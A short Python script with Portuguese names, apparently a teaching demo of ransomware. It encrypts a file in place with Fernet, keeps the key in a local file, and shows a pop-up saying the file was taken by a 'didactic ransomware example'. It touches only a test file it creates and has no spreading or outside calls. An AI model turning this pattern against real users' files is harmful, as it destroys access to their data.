from pathlib import Path
from cryptography.fernet import Fernet
import tkinter as tk
from tkinter import messagebox

KEY_FILE = Path("chave.key")


def gerar_chave(caminho_chave: Path = KEY_FILE) -> bytes:
    chave = Fernet.generate_key()
    caminho_chave.write_bytes(chave)
    return chave


def carregar_chave(caminho_chave: Path = KEY_FILE) -> bytes:
    if not caminho_chave.exists():
        return gerar_chave(caminho_chave)
    return caminho_chave.read_bytes()


def criptografar_arquivo(caminho_arquivo: str, caminho_chave: Path = KEY_FILE) -> Path:
    chave = carregar_chave(caminho_chave)
    fernet = Fernet(chave)

    arquivo = Path(caminho_arquivo)
    dados_originais = arquivo.read_bytes()
    dados_criptografados = fernet.encrypt(dados_originais)

    arquivo.write_bytes(dados_criptografados)
    return arquivo


def descriptografar_arquivo(caminho_enc: str, caminho_chave: Path = KEY_FILE) -> Path:
    chave = carregar_chave(caminho_chave)
    fernet = Fernet(chave)

    arquivo_enc = Path(caminho_enc)
    dados_criptografados = arquivo_enc.read_bytes()
    dados_originais = fernet.decrypt(dados_criptografados)

    nome_base = arquivo_enc.name[:-4] if arquivo_enc.name.endswith(".enc") else f"dec_{arquivo_enc.name}"
    saida = arquivo_enc.with_name(nome_base)
    saida.write_bytes(dados_originais)
    return saida


if __name__ == "__main__":
    exemplo = Path("documento.txt")
    exemplo.write_text("Dados confidenciais de teste.", encoding="utf-8")

    enc = criptografar_arquivo(str(exemplo))
    print("Criptografado em:", enc)

    root = tk.Tk()
    root.withdraw()

    messagebox.showwarning("Atenção", f"Arquivo: {enc} foi pego de exemplo didatico de ransomware!")

    root.destroy()
